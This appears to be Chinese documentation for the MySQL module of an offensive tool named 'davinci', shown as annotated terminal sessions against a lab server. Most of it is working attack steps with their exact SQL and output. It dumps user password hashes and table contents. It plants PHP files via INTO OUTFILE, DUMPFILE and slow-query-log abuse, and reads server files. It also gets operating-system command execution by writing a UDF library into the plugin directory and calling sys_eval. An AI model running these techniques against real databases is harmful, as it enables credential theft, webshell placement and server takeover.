# MySQL





## 功能总览



- 交互式命令行
- 非交互式命令
- 自动化信息收集
- 文件写入
- 文件读取
- 通过udf执行系统命令



## 交互式命令行



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql shell -H 192.168.83.129 -P 3306 -p 123456
2024/09/07 13:52:42 [info] connecting target...
> select version()
2024/09/07 13:53:04 [info] execute sql: select version()
+-----------+
| VERSION() |
+-----------+
| 5.7.44    |
+-----------+
> exit
```



## 非交互式命令



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql exec -H 192.168.83.129 -P 3306  -p 123456 -c "select version()"
2024/09/07 13:55:03 [info] connecting target...
2024/09/07 13:55:03 [info] execute sql: select version()
+-----------+
| VERSION() |
+-----------+
| 5.7.44    |
+-----------+
```



## 自动化信息收集

收集逻辑如下：

- 获取版本信息
- 获取数据库用户列表
- 获取数据库列表
- 遍历数据库获取所有表（自动排除自带的库）
- 获取每张表的结构，数据量以及前5行数据
- 获取secure_file_priv配置
- 获取plugin_dir配置



使用方式

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql auto_gather -H 192.168.83.129 -P 3306 -p 123456
2024/09/07 14:54:05 [info] connecting target...
2024/09/07 14:54:05 [info] get version
2024/09/07 14:54:05 [info] execute sql: select version(),@@version_compile_os,@@version_compile_machine;
+-----------+----------------------+---------------------------+
| VERSION() | @@VERSION COMPILE OS | @@VERSION COMPILE MACHINE |
+-----------+----------------------+---------------------------+
| 5.7.44    | Linux                | x86_64                    |
+-----------+----------------------+---------------------------+
2024/09/07 14:54:05 [info] execute sql: select count(*) from information_schema.columns where table_schema = 'mysql' and table_name = 'user' and column_name = 'password'
2024/09/07 14:54:05 [info] get users
2024/09/07 14:54:05 [info] execute sql: select user,host,authentication_string from mysql.user;
+---------------+-----------+-------------------------------------------+
|     USER      |   HOST    |           AUTHENTICATION STRING           |
+---------------+-----------+-------------------------------------------+
| root          | localhost | *B40F8C95ACABDF536CC3B865D20ABD1BDEC478C2 |
| mysql.session | localhost | *THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE |
| mysql.sys     | localhost | *THISISNOTAVALIDPASSWORDTHATCANBEUSEDHERE |
| root          | %         | *B40F8C95ACABDF536CC3B865D20ABD1BDEC478C2 |
+---------------+-----------+-------------------------------------------+
2024/09/07 14:54:05 [info] get databases
2024/09/07 14:54:05 [info] execute sql: show databases;
+--------------------+
|      DATABASE      |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| sys                |
+--------------------+
2024/09/07 14:54:05 [info] exclude databbase(built-in): information_schema,mysql,performance_schema,sys
2024/09/07 14:54:05 [info] execute sql: select @@secure_file_priv
+-----------------------+
|  @@SECURE FILE PRIV   |
+-----------------------+
| /var/lib/mysql-files/ |
+-----------------------+
2024/09/07 14:54:05 [info] execute sql: select @@plugin_dir
+--------------------------+
|       @@PLUGIN DIR       |
+--------------------------+
| /usr/lib64/mysql/plugin/ |
+--------------------------+
```





## 文件写入



支持三种方式写文件：

- into outfile
- into dumpfile
- 慢查询日志导出

其中前两者的利用限制条件是一样，都受secure_file_priv的影响

| secure_file_priv  Value | 说明                     |
| ----------------------- | ------------------------ |
| NULL                    | 不允许导入或导出         |
| /tmp                    | 只允许在/tmp目录导入导出 |
| 空                      | 不限制目录               |

不同之处在于dumpfile不会主动在末尾添加换行，一般用于写二进制文件，建议优先选择dumpfile。

下面的三种写文件方式，均支持两个参数来指定写入的内容：

- -C：直接在命令行指定写入内容
- -s：指定源文件路径，程序会读取本地文件来作为写入内容



### outfile写文件

将1.php写到目标的/var/lib/mysql-files/1.php

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql writefile -H 192.168.83.129 -p 123456  --outfile  -s ./1.php -t /var/lib/mysql-files/1.php
2024/09/07 15:07:03 [info] connecting target...
2024/09/07 15:07:03 [info] write file by outfile
2024/09/07 15:07:03 [info] execute sql: select 0x312e7068700a into outfile '/var/lib/mysql-files/1.php'
2024/09/07 15:07:03 [info] write success
```



也可以在命令行中通过`-C`指定写入内容：

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql writefile -H 192.168.83.129 -p 123456  --outfile  -C '<?php phpinfo(); ?>' -t /var/lib/mysql-files/2.php
2024/09/07 15:17:58 [info] connecting target...
2024/09/07 15:17:58 [info] write file by outfile
2024/09/07 15:17:58 [info] execute sql: select 0x3c3f70687020706870696e666f28293b203f3e into outfile '/var/lib/mysql-files/2.php'
2024/09/07 15:17:58 [info] write success
```



### dumpfile写文件



将1.zip写到目标的/var/lib/mysql-files/1.zip

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql writefile -H 192.168.83.129 -p 123456  --dumpfile  -s 1.zip -t /var/lib/mysql-files/1.zip
2024/09/07 15:24:42 [info] connecting target...
2024/09/07 15:24:42 [info] write file by dumpfile
2024/09/07 15:24:42 [info] execute sql: select 0x504b03040a0000000000095b2459603f7b27140000001400000005001c00312e7068705554090003e1d2d766e4d2d76675780b0001040000000004000000003c3f70687020706870696e666f28293b203f3e0a504b01021e030a0000000000095b2459603f7b271400000014000000050018000000000001000000a48100000000312e7068705554050003e1d2d76675780b000104000000000400000000504b050600000000010001004b000000530000000000 into dumpfile '/var/lib/mysql-files/1.zip'
2024/09/07 15:24:42 [info] write success
```





### 慢查询日志写文件



该方式的原理是在开启了slow_query_log之后，当发生慢查询时，会将查询记录写到slow_query_log_file配置的日志文件路径。

慢查询日志写文件不受secure_file_priv的影响，不过由于日志格式的问题，写出来的文件会带有杂质，但写PHP文件之类的场景还是可用的。



将1.php写到目标的/tmp/1.php

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql writefile -H 192.168.83.129 -p 123456  --slowlog  -C '<?php phpinfo(); ?>' -t /tmp/1.php
2024/09/07 14:51:09 [info] connecting target...
2024/09/07 14:51:09 [info] write file by slow query log
2024/09/07 14:51:09 [info] execute sql: show variables like '%slow_query_log%'
+---------------------+--------------------------------------+
|    VARIABLE NAME    |                VALUE                 |
+---------------------+--------------------------------------+
| slow_query_log      | OFF                                  |
| slow_query_log_file | /var/lib/mysql/325c4fac9886-slow.log |
+---------------------+--------------------------------------+
2024/09/07 14:51:09 [info] execute sql: show global variables like '%long_query_time%'
2024/09/07 14:51:09 [info] execute sql: set global slow_query_log=1
2024/09/07 14:51:09 [info] execute sql: set global slow_query_log_file='/tmp/1.php'
2024/09/07 14:51:09 [info] execute sql: select '<?php phpinfo(); ?>' or sleep(11.000000);
+--------------------------------+
|    '<?PHP PHPINFO(); ?>' OR    |
|        SLEEP(11.000000)        |
+--------------------------------+
|                              0 |
+--------------------------------+
2024/09/07 14:51:20 [info] execute sql: set global slow_query_log=OFF
2024/09/07 14:51:20 [info] execute sql: set global slow_query_log_file='/var/lib/mysql/325c4fac9886-slow.log'
```



最终写入文件如下：

```bash
bash-4.2# cat /tmp/1.php
mysqld, Version: 5.7.44 (MySQL Community Server (GPL)). started with:
Tcp port: 3306  Unix socket: /var/run/mysqld/mysqld.sock
Time                 Id Command    Argument
# Time: 2024-09-07T06:51:20.649031Z
# User@Host: root[root] @  [192.168.83.128]  Id:    19
# Query_time: 11.000932  Lock_time: 0.000000 Rows_sent: 1  Rows_examined: 0
SET timestamp=1725432680;
select '<?php phpinfo(); ?>' or sleep(11.000000);
```



## 文件读取



支持两种方式读文件：

- load data infile 
- load_file()

两种方式均受secure_file_priv配置的限制。



### infile读文件



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql readfile -H 192.168.83.129 -p 123456  --infile -t /var/lib/mysql-files/1.php
2024/09/07 15:14:19 [info] connecting target...
2024/09/07 15:14:19 [info] [info] load file by infile
2024/09/07 15:14:19 [info] execute sql: select @@secure_file_priv
+-----------------------+
|  @@SECURE FILE PRIV   |
+-----------------------+
| /var/lib/mysql-files/ |
+-----------------------+
2024/09/07 15:14:19 [info] not set current db, choose sys
2024/09/07 15:14:19 [info] execute sql: use sys
2024/09/07 15:14:19 [info] get tables in sys
2024/09/07 15:14:19 [info] execute sql: SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES where TABLE_SCHEMA='sys';
2024/09/07 15:14:19 [info] execute sql: CREATE TABLE WpQSuYzYoU(FIELDS TEXT);
2024/09/07 15:14:19 [info] execute sql: load data infile '/var/lib/mysql-files/1.php' into table WpQSuYzYoU  FIELDS TERMINATED BY '\n'
2024/09/07 15:14:19 [info] execute sql: select FIELDS from WpQSuYzYoU
2024/09/07 15:14:19 [info] execute sql: drop table WpQSuYzYoU
<?php phpinfo(); ?>
```



### load_file读文件



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql readfile -H 192.168.83.129 -p 123456  --load_file -t /var/lib/mysql-files/1.php
2024/09/07 15:24:45 [info] connecting target...
2024/09/07 15:24:45 [info] load file by loadfile()
2024/09/07 15:24:45 [info] execute sql: select replace(load_file('/var/lib/mysql-files/1.php'),'\r','\n');
<?php phpinfo(); ?>
```





## 利用UDF执行系统命令



操作过程：

1. 通过dumpfile 写二进制文件(so/dll)到plugin_dir配置指向的插件目录
2. 然后通过插件创建UDF
3. 通过udf执行系统命令

实际上有两个限制：

- dumpfile受到secure_file_priv限制，因此secure_file_priv需要为空或者为plugin_dir的父目录
- MySQL数据库的启动用户需要有plugin_dir的写权限



使用方式：

```
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql udf_osshell -H 192.168.83.129 -p 123456
2024/09/07 16:12:33 [info] connecting target...
2024/09/07 16:12:33 [info] execute sql: select name from mysql.func;
2024/09/07 16:12:33 [info] start create udf
2024/09/07 16:12:33 [info] execute sql: select @@plugin_dir,version(),@@version_compile_os,@@version_compile_machine;
2024/09/07 16:12:33 [info] os: Linux , platform: x86_64
2024/09/07 16:12:33 [info] write file by dumpfile
2024/09/07 16:12:33 [info] execute sql: select 0x7f......00 into dumpfile '/usr/lib64/mysql/plugin/mysql_udf_wuHCS.so'
2024/09/07 16:12:33 [info] write success
2024/09/07 16:12:33 [info] write udf success
2024/09/07 16:12:33 [info] execute sql: create function sys_eval returns string soname 'mysql_udf_wuHCS.so'
2024/09/07 16:12:33 [info] create udf success
> whoami
2024/09/07 16:12:38 [info] execute sql: select sys_eval('whoami');
mysql
> exit
```



在加载过一次UDF后，不会主动删除，因此第二次使用udf_osshell在同一目标执行系统命令，无需重写UDF，可以直接使用：

```
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql udf_osshell -H 192.168.83.129 -p 123456
2024/09/07 16:13:35 [info] connecting target...
2024/09/07 16:13:35 [info] execute sql: select name from mysql.func;
2024/09/07 16:13:35 [info] udf sys_eval already exist
> ls -al /
2024/09/07 16:13:40 [info] execute sql: select sys_eval('ls -al /');
total 68
drwxr-xr-x   1 root root 4096 Sep  4 11:01 .
drwxr-xr-x   1 root root 4096 Sep  4 11:01 ..
-rwxr-xr-x   1 root root    0 Sep  4 11:01 .dockerenv
lrwxrwxrwx   1 root root    7 Dec 13  2023 bin -> usr/bin
dr-xr-xr-x   2 root root 4096 Apr 11  2018 boot
drwxr-xr-x   5 root root  360 Sep  4 11:01 dev
drwxr-xr-x   2 root root 4096 Dec 14  2023 docker-entrypoint-initdb.d
lrwxrwxrwx   1 root root   34 Dec 14  2023 entrypoint.sh -> usr/local/bin/docker-entrypoint.sh
drwxr-xr-x   1 root root 4096 Sep  4 11:01 etc
drwxr-xr-x   2 root root 4096 Apr 11  2018 home
lrwxrwxrwx   1 root root    7 Dec 13  2023 lib -> usr/lib
lrwxrwxrwx   1 root root    9 Dec 13  2023 lib64 -> usr/lib64
drwxr-xr-x   2 root root 4096 Apr 11  2018 media
drwxr-xr-x   2 root root 4096 Apr 11  2018 mnt
drwxr-xr-x   2 root root 4096 Apr 11  2018 opt
dr-xr-xr-x 404 root root    0 Sep  4 11:01 proc
dr-xr-x---   1 root root 4096 Sep  4 11:03 root
drwxr-xr-x   1 root root 4096 Dec 14  2023 run
lrwxrwxrwx   1 root root    8 Dec 13  2023 sbin -> usr/sbin
drwxr-xr-x   2 root root 4096 Apr 11  2018 srv
dr-xr-xr-x  13 root root    0 Sep  4 11:01 sys
drwxrwxrwt   1 root root 4096 Sep  4 11:02 tmp
drwxr-xr-x   1 root root 4096 Dec 13  2023 usr
drwxr-xr-x   1 root root 4096 Dec 13  2023 var
```



除了交互式的执行系统命令，也可以通过`--no-interactive`和`-c`选项来执行单条系统命令。

```
┌──(root㉿kali)-[~/tools]
└─# ./davinci mysql udf_osshell -H 192.168.83.129 -p 123456 --no-interactive -c "pwd"
2024/09/07 16:17:14 [info] connecting target...
2024/09/07 16:17:14 [info] execute sql: select name from mysql.func;
2024/09/07 16:17:14 [info] udf sys_eval already exist
2024/09/07 16:17:14 [info] execute sql: select sys_eval('pwd');
/var/lib/mysql
```

注：工具目前直接集成了MSF框架中编译好的MySQL UDF，支持linux、windows在X86_32、X86_64架构的UDF。
